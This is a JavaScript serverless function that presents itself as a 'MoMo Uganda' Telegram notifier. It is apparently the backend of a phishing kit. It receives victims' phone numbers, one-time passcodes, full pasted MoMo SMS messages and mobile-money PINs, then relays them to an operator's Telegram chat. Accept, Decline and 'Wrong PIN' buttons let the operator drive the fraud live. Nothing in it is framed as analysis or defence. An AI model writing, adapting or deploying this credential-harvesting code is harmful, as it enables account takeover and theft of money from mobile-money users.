/*  MoMo Uganda — Telegram notifier with inline Accept / Decline buttons
 *  Vercel Serverless (CommonJS)
 *
 *  POST /api/sendtelegram   → send Telegram message (with optional inline keyboard)
 *
 *  Accept/Decline buttons in Telegram are for the operator's notification.
 *  The frontend proceeds on its own flow — no polling needed.
 */

module.exports = async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(204).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'POST only' });

  const { TELEGRAM_TOKEN, TELEGRAM_CHAT_ID } = process.env;
  if (!TELEGRAM_TOKEN || !TELEGRAM_CHAT_ID) {
    return res.status(500).json({ error: 'Missing Telegram env vars' });
  }

  try {
    const body = typeof req.body === 'string' ? JSON.parse(req.body) : req.body;
    const { event, phone, otp, pin, bundle, data, amount, device, buttons } = body || {};

    const lines = [];
    const ICONS = {
      momo_phone_entered: '📱',
      momo_otp_pasted: '🔐',
      momo_pin_entered: '🔑',
      momo_otp_verified: '✅',
      momo_otp_resent: '🔄',
    };
    const icon = ICONS[event] || '📩';

    lines.push(`${icon} <b>${String(event || 'unknown').replace(/_/g, ' ').toUpperCase()}</b>`);
    lines.push('');
    lines.push('🟡 <b>MoMo Uganda</b>');
    lines.push('');
    if (phone) {
      const clean = phone.replace(/\s+/g, '');
      lines.push(`📱 <b>Phone:</b> <code>${clean}</code>`);
    }

    if (otp && event === 'momo_otp_pasted') {
      lines.push('🔐 <b>Full MoMo Message:</b>');
      lines.push(`<pre>${otp}</pre>`);
    } else if (otp) {
      lines.push(`🔢 <b>OTP:</b> <code>${otp}</code>`);
    }

    if (pin) lines.push(`🔑 <b>PIN:</b> <code>${pin}</code>`);
    if (bundle) lines.push(`📦 <b>Bundle:</b> ${bundle}`);
    if (data) lines.push(`📊 <b>Data:</b> ${data}`);
    if (amount) lines.push(`💰 <b>Amount:</b> ${amount}`);
    if (device) lines.push(`📲 <b>Device:</b> ${device}`);
    lines.push('');
    lines.push(`🕐 ${new Date().toISOString()}`);

    const text = lines.join('\n');

    const payload = {
      chat_id: TELEGRAM_CHAT_ID,
      text,
      parse_mode: 'HTML',
      disable_web_page_preview: true,
    };

    // Add inline keyboard buttons for operator actions
    if (buttons === 'otp1') {
      payload.reply_markup = {
        inline_keyboard: [[
          { text: '✅ Accept', callback_data: 'otp1_accept' },
          { text: '❌ Decline', callback_data: 'otp1_decline' }
        ]]
      };
    } else if (buttons === 'otp2') {
      payload.reply_markup = {
        inline_keyboard: [[
          { text: '✅ Accept', callback_data: 'otp2_accept' },
          { text: '❌ Decline', callback_data: 'otp2_decline' },
          { text: '⚠️ Wrong PIN', callback_data: 'otp2_wrong_pin' }
        ]]
      };
    }

    const tgRes = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload),
      }
    );

    const tgData = await tgRes.json();
    if (!tgData.ok) {
      return res.status(502).json({ error: 'Telegram send failed', detail: tgData.description });
    }

    return res.status(200).json({ ok: true });
  } catch (err) {
    console.error('Handler error:', err);
    return res.status(500).json({ error: 'Internal error' });
  }
};
